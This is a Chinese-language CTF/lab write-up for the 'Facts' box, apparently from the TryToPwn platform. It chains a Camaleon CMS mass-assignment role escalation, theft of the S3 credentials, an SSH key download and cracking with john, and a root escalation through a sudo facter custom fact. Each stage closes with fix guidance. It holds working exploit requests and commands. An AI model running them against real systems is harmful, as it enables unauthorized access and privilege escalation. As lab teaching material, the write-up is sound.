# Facts — 完整技术题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

Facts 是一个基于 Ruby on Rails 和 Camaleon CMS 的内容网站。站点后台负责用户资料、站点设置和文件存储配置；公开媒体通过 S3 兼容对象存储提供。靶机将 Camaleon CMS、MinIO、OpenSSH 与 Facter 放在同一台 Linux 主机中，保留各组件真实的处理逻辑和权限边界。

直接访问目标 IP 的 HTTP/80 入口：

```text
http://<靶机IP>:80/
```

Facts CMS 是 Nginx 默认 HTTP VirtualHost，不需要额外 hosts 映射。

主要服务如下：

| 服务 | 端口 | 用途 |
|---|---:|---|
| HTTP | 80/tcp | Nginx 反向代理到 Camaleon CMS |
| SSH | 22/tcp | trivia 用户的公钥认证 |
| MinIO S3 API | 54321/tcp | 站点媒体和内部对象存储 |
| MinIO Console | 9001/tcp | 仅绑定容器回环地址，不对外开放 |

本 Lab 固定使用 Camaleon CMS 2.9.0、Ruby 3.3.7、Rails 8.0.1、MinIO RELEASE.2025-09-07T16-13-09Z、OpenSSH 9.9p1 和 Facter 4.10.0。该环境由 TryToPwn 基于真实组件独立构建，保留真实服务处理逻辑和权限边界。

攻击链依赖三个不同的信任边界：Web 应用的用户属性更新、CMS 到对象存储的凭据管理，以及低权限用户调用 root 权限系统工具时的扩展加载行为。每个阶段都需要分别验证，不能把“取得管理员后台”直接等同于获得主机 root 权限。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN cms-admin-flag -->
## 第一阶段：通过 Mass Assignment 取得 CMS 管理权限

### 目标与前置条件

从公开 Facts 网站开始，取得站点管理权限，检查文件存储配置，并利用其中的对象存储凭据恢复主机 SSH 身份材料。最终以 trivia 用户建立 SSH 立足点，读取 User Flag。

### 注册、登录与账户资料更新

先访问首页，确认网站正常提供内容。公开媒体路径 `/randomfacts/logo.svg` 返回 SVG 文件，说明媒体请求由站点前端转发到后端对象存储。

Camaleon CMS 开放了用户注册。通过 `/admin/register` 创建普通账户，再从 `/admin/login` 登录。登录后进入个人资料编辑页面：

```text
http://facts.trytopwn.test/admin/profile/edit
```

个人资料页面包含密码更新表单。检查表单的提交地址，可以看到它使用真实的 `updated_ajax` 路由，路径中包含当前用户 ID。这个细节值得关注：密码更新操作不只是修改密码，还会将表单提交的数据交给服务端的用户对象更新逻辑。

Camaleon CMS 2.9.0 对应的控制器位于：

[Camaleon CMS 2.9.0 — users_controller.rb](https://github.com/owen2345/camaleon-cms/blob/c3292fef7a84543a65584cab654a39b25bc7f523/app/controllers/camaleon_cms/admin/users_controller.rb)

其中 `updated_ajax` 方法的关键逻辑为：

```ruby
def updated_ajax
  @user = current_site.users.find(params[:user_id])
  update_session = current_user_is?(@user)
  @user.update(params.require(:password).permit!)
  render inline: @user.errors.full_messages.join(', ')
  update_auth_token_in_cookie @user.auth_token if update_session && @user.saved_change_to_password_digest?
end
```

这里的问题不是缺少登录认证，也不是 CSRF 校验失效。应用确实要求用户登录，并且正常表单仍包含 Rails authenticity token。缺陷在于服务端使用了 `permit!`：它允许 `password` 参数对象中的所有字段进入 Active Record 更新操作，而没有为密码更新场景建立字段白名单。

因此，请求中除了密码和密码确认字段外，还可以提交用户模型的其他可写属性，例如角色字段。对当前登录用户提交包含管理员角色的更新数据后，服务端会把该字段一并写入用户记录。普通用户由此越权成为站点管理员。

在浏览器开发者工具中观察表单请求，或在授权测试中重放请求时，应保留原表单的 CSRF token，并使用页面给出的实际用户 ID 和路由。关键请求结构如下，省略了动态 token 和用户 ID：

```http
POST /admin/users/<user_id>/updated_ajax HTTP/1.1
Host: facts.trytopwn.test
Content-Type: application/x-www-form-urlencoded

_method=patch&authenticity_token=<csrf_token>&password[password]=<current_password>&password[password_confirmation]=<current_password>&password[role]=admin
```

请求成功后重新访问 `/admin/dashboard`。如果会话仍然有效并能正常显示管理仪表板，说明角色变更已经生效。这里验证的是服务端授权状态，而不是仅凭 HTTP 200 推断提权成功。

### 从站点文件系统设置中取得 S3 凭据

进入站点设置中的文件系统配置：

```text
/admin/settings/site?tab=filesystem
```

Camaleon CMS 将 S3 访问密钥、Secret Key、Bucket 名称和区域保存在站点选项中。管理员页面可以读取这些配置值。当前站点使用的媒体 Bucket 为 `randomfacts`，而 S3 API 位于 `facts.trytopwn.test:54321`。

使用从页面取得的访问密钥配置 AWS CLI。以下命令中的凭据应替换为当前站点设置中实际显示的值：

```bash
$ export AWS_ACCESS_KEY_ID='<filesystem_s3_access_key>'
$ export AWS_SECRET_ACCESS_KEY='<filesystem_s3_secret_key>'
$ aws --endpoint-url http://facts.trytopwn.test:54321 s3 ls
PRE internal/
PRE randomfacts/
```

对象存储中存在两个 Bucket：

- `randomfacts`：网站公开媒体使用的 Bucket，Nginx 将 `/randomfacts/` 路径代理到 MinIO。
- `internal`：保存内部对象，不通过网站公开媒体路径提供。

使用相同凭据列出内部 Bucket 并下载其中的 SSH 私钥：

```bash
$ aws --endpoint-url http://facts.trytopwn.test:54321 s3 ls s3://internal/
2025-...  id_ed25519

$ aws --endpoint-url http://facts.trytopwn.test:54321 s3 cp s3://internal/id_ed25519 ./id_ed25519
download: s3://internal/id_ed25519 to ./id_ed25519
```

下载的文件是加密的 OpenSSH Ed25519 私钥。它不是可以直接用于 SSH 的明文密钥；还需要恢复私钥口令。

### 提交 CMS 管理阶段 Flag

在站点文件系统设置中读取 `filesystem_s3_secret_key` 后，将其作为本阶段的完整 Flag 提交。该值就是 MinIO 中 `facts-cms` 用户的真实 S3 Secret Key，下一阶段将使用同一凭据对对象存储 API 请求进行签名。

Camaleon 的 `SettingsController` 在站点设置页面执行 `validate_role`，并调用 `authorize! :manage, :settings`。普通注册用户只有默认的 client 权限，不能读取该设置；通过账户属性越权取得站点管理员角色后，玩家才可以正常打开文件系统设置页面。独立 E2E 会验证管理员取得的 Secret Key 与版本化 Flag 精确一致、该凭据能够访问 MinIO，以及普通注册用户被设置页拒绝。

### 原理与修复

这条 Web 阶段涉及两个连续的权限问题：

1. **Mass Assignment**：密码更新处理将请求中的用户属性交给模型更新，并使用 `permit!` 放行全部字段。由于 `role` 也属于可写属性，普通用户能够通过正常登录后的资料更新请求改变自己的站点角色。修复时应使用明确的字段白名单，只允许密码和密码确认字段；角色、权限及账户状态必须由独立且经过授权的管理流程修改。
2. **敏感凭据暴露**：站点文件系统设置将 S3 Secret Key 回显给管理员，且该凭据同时拥有内部 Bucket 的访问权限。管理员权限因此可以扩展成对象存储访问能力。修复时应避免在管理页面回显 Secret Key，采用最小权限、短期凭据或服务端身份授权，并将内部身份材料与公开媒体资产隔离。

这两个问题分别破坏了账户字段级授权和存储凭据边界；只隐藏设置入口或更换网站登录密码不能解决根因。

<!-- TTP-WRITEUP:STAGE:END cms-admin-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第二阶段：从对象存储到主机 User Flag

### 目标与前置条件

本阶段以前一阶段取得的 S3 Secret Key 为前置条件。该凭据既是 CMS Admin Flag，也是 MinIO `facts-cms` 用户的真实认证凭据。目标是访问内部对象存储、恢复 SSH 身份材料，以 `trivia` 用户建立主机立足点，并读取 User Flag。

### 恢复 SSH 私钥口令

John the Ripper 本身不直接读取 OpenSSH 私钥格式，需要先用 `ssh2john.py` 将私钥转换成 John 可识别的哈希记录。不同发行版可能将辅助脚本放在 `/usr/lib/john/` 或 `/usr/share/john/`，应先确认本机实际路径。本 Lab 的 Debian 独立攻击者环境使用 `/usr/lib/john/ssh2john.py`。

```bash
$ python3 /usr/lib/john/ssh2john.py id_ed25519 > id_ed25519.hash
$ john --wordlist=/path/to/wordlist.txt id_ed25519.hash
Loaded 1 password hash (SSH, SSH private key ...)
...
1g ... DONE
```

查看破解结果：

```bash
$ john --show id_ed25519.hash
id_ed25519:dragonballz

1 password hash cracked, 0 left
```

恢复出的口令为 `dragonballz`。使用 ssh-keygen 移除本地副本的口令保护，避免 SSH 客户端交互式询问：

```bash
$ chmod 0600 id_ed25519
$ ssh-keygen -p -P 'dragonballz' -N '' -f id_ed25519
```

私钥权限需要是当前用户可读且不允许其他用户访问；OpenSSH 会拒绝权限过于宽松的私钥文件。

### SSH 立足点与 User Flag

使用恢复的私钥连接 trivia：

```bash
$ ssh -i id_ed25519 trivia@facts.trytopwn.test
```

确认当前身份并读取 User Flag：

```bash
trivia@facts:~$ id -un
trivia

trivia@facts:~$ cat /home/william/user.txt
TTP{<user-flag>}
```

这里需要区分两个本地账户：当前 SSH 会话属于 `trivia`，而文件位于 `/home/william/user.txt`。该文件的属主和权限为 `root:william 0644`。虽然 trivia 不是 william 用户，也不属于 william 组，但文件的其他用户读取位被设置，因此 trivia 可以读取它。读取该文件并不意味着已经切换为 william 身份。

本阶段的独立攻击者 E2E 已从真实网站注册开始，完成登录、角色提升、S3 凭据读取、Bucket 枚举、私钥下载、口令恢复、公钥 SSH 登录，并将读取到的内容与版本化 User Flag 精确比较。

### 原理与修复

**SSH 私钥口令强度不足**：加密私钥可以被离线审计，弱口令无法抵御字典攻击。应使用高熵口令、保护私钥存储，并在发现泄露后轮换密钥。不要把可用于登录主机的私钥放在 Web 应用凭据可以直接读取的对象存储区域中。

<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第三阶段：滥用 Facter 自定义事实取得 Root Flag

### 目标与前置条件

本阶段以前一阶段取得的 trivia SSH 会话为起点。目标不是再次利用 Web 漏洞，而是检查 trivia 被授予的本机管理权限，并判断该权限是否允许加载用户可控的代码。

### 检查 sudo 授权

登录 trivia 后，先检查 sudo 规则：

```bash
trivia@facts:~$ sudo -l
User trivia may run the following commands on facts:
    (root) NOPASSWD: /usr/bin/facter
```

该规则允许 trivia 无需密码，以 root 身份执行 `/usr/bin/facter`。Facter 是 Puppet 生态中的系统事实收集工具，能够查询操作系统、网络、硬件和运行环境信息。它还支持通过 Ruby 文件定义自定义事实（custom facts）。

单独允许执行一个系统信息工具不一定安全问题；真正需要检查的是：该工具是否会加载调用者能够控制的 Ruby 文件，以及加载动作发生在什么权限上下文中。

确认目标版本：

```bash
trivia@facts:~$ sudo -n /usr/bin/facter --version
4.10.0
```

### 利用自定义 Ruby Fact 的加载机制

Facter 支持通过 `--custom-dir` 指定额外的自定义事实目录。目录中的 Ruby 文件会被 Facter 加载，文件可以使用 `Facter.add` 注册新事实，并通过 `setcode` 定义事实值的计算逻辑。

当前 sudo 规则没有限制 Facter 的参数，也没有将自定义事实目录固定为 root 所有且不可被 trivia 修改的位置。因此，trivia 可以在自己可写的目录中创建 Ruby 文件，再让 sudo 以 root 身份运行 Facter 并加载该文件。

创建一个只读取 Root Flag 的自定义事实：

```ruby
Facter.add(:root_flag) do
  setcode do
    File.read('/root/root.txt')
  end
end
```

保存为 `/tmp/ttp-facts/root_flag.rb`，然后指定该目录查询新事实：

```bash
trivia@facts:~$ mkdir -p /tmp/ttp-facts

trivia@facts:~$ cat > /tmp/ttp-facts/root_flag.rb <<'RUBY'
Facter.add(:root_flag) do
  setcode do
    File.read('/root/root.txt')
  end
end
RUBY

trivia@facts:~$ chmod 0644 /tmp/ttp-facts/root_flag.rb

trivia@facts:~$ sudo -n /usr/bin/facter --custom-dir /tmp/ttp-facts root_flag
TTP{<root-flag>}
```

命令能够读取只有 root 可读的 `/root/root.txt`，证明自定义事实代码是在 root 权限上下文中执行。此时取得的不是 Facter 输出的普通系统信息，而是由调用者控制的 Ruby 代码读取了 root 专属文件。

本阶段的独立攻击者 E2E 会从 trivia SSH 会话创建自定义 Ruby Fact，执行 Facter 查询，并将输出与版本化 Root Flag 精确比较。测试同时确认 sudo 命令版本为 4.10.0，避免把其他程序或模拟输出误认为目标利用成功。

### 原理与修复

Facter 的自定义事实机制本身是正常扩展功能：管理员可以通过 Ruby 代码补充系统信息。但当一个低权限用户能够同时控制自定义事实文件和加载目录，又能通过 sudo 让 Facter 以 root 运行时，扩展机制就成为了代码执行边界。

这不是 Facter 必须存在的漏洞，也不是 sudo 本身存在通用提权漏洞。问题来自 sudo 授权策略没有考虑程序的扩展加载能力和参数可控性。

修复方式：

- 移除 trivia 对 root Facter 的免密 sudo 授权；如果确实需要查询系统事实，应以非特权身份执行。
- 不要允许低权限用户通过参数指定 root 进程加载的自定义事实目录。
- 自定义事实文件及其父目录应由 root 所有，低权限账户不可写。
- 对必须以 root 执行的工具使用经过审计的固定参数包装器，避免开放任意参数和插件目录。
- 对 sudo 规则进行最小权限审查，不能仅凭可执行文件看似只读或只用于信息收集，就认定它适合授予 root 权限。

Root Flag 文件权限为 `root:root 0600`。只有在 Facter 以 root 权限加载用户控制的 Ruby 事实后，才跨越了该文件的权限边界。
<!-- TTP-WRITEUP:STAGE:END root-flag -->

## 全链验证记录

当前唯一支持的 1.1.0 版本包含三枚独立 Flag。独立攻击者 E2E 从普通注册与登录开始，验证 Mass Assignment、受保护的文件系统设置读取、S3 凭据认证、内部 Bucket 枚举、SSH 私钥口令恢复、User Flag 与 Facter Root Flag。CI 同时校验三个独立 Flag 与两个 Challenge 的全部问答答案；完整攻击链以 PR #255 最新提交的 GitHub Actions 结果为准。

- [Camaleon CMS 2.9.0 source](https://github.com/owen2345/camaleon-cms/tree/c3292fef7a84543a65584cab654a39b25bc7f523)
- [Facter 4.10.0 source](https://github.com/puppetlabs/facter/tree/4.10.0)
- [CVE-2025-2304](https://nvd.nist.gov/vuln/detail/CVE-2025-2304)

Flag 的真实值不写入题解文档；验证时以版本化 Manifest 和 Challenge 的答案映射为准。
